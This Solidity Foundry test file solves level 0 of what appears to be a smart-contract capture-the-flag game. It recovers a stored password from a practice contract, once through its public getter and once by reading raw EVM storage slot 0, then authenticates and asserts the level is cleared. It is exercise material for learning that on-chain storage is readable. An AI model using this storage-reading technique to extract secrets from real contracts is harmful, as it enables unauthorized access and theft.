//SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../../src/levels/Level00_Instance.sol";

contract Level00Test is Test {
    Instance public level;

    function setUp() public {
        level = new Instance("narcotechs");
    }

    function test_ExploitViaPublicGetter() public {
        //method-1==>auto generated public getter
        string memory password = level.password();

        console.log("Password found via getter", password);

        //authenticate
        level.authenticate(password);

        //assert we won
        bool cleared = level.getCleared();
        assertTrue(cleared, "Level not cleared");

        console.log("Level 0 cleared via public getter!");
    }

    function test_ExploitViaStorageRead() public {
        //raw evm storage read
        bytes32 rawSlot = vm.load(address(level), bytes32(0));

        //extract length
        uint256 length = uint256(uint8(rawSlot[31])) / 2;

        //extract the bytes
        bytes memory strBytes = new bytes(length);
        for (uint256 i = 0; i < length; i++) {
            strBytes[i] = rawSlot[i];
        }

        //convert to string
        string memory password = string(strBytes);
        console.log(password);
        level.authenticate(password);
        bool cleared = level.getCleared();
        assertTrue(cleared, "Level Not Cleared");
    }
}
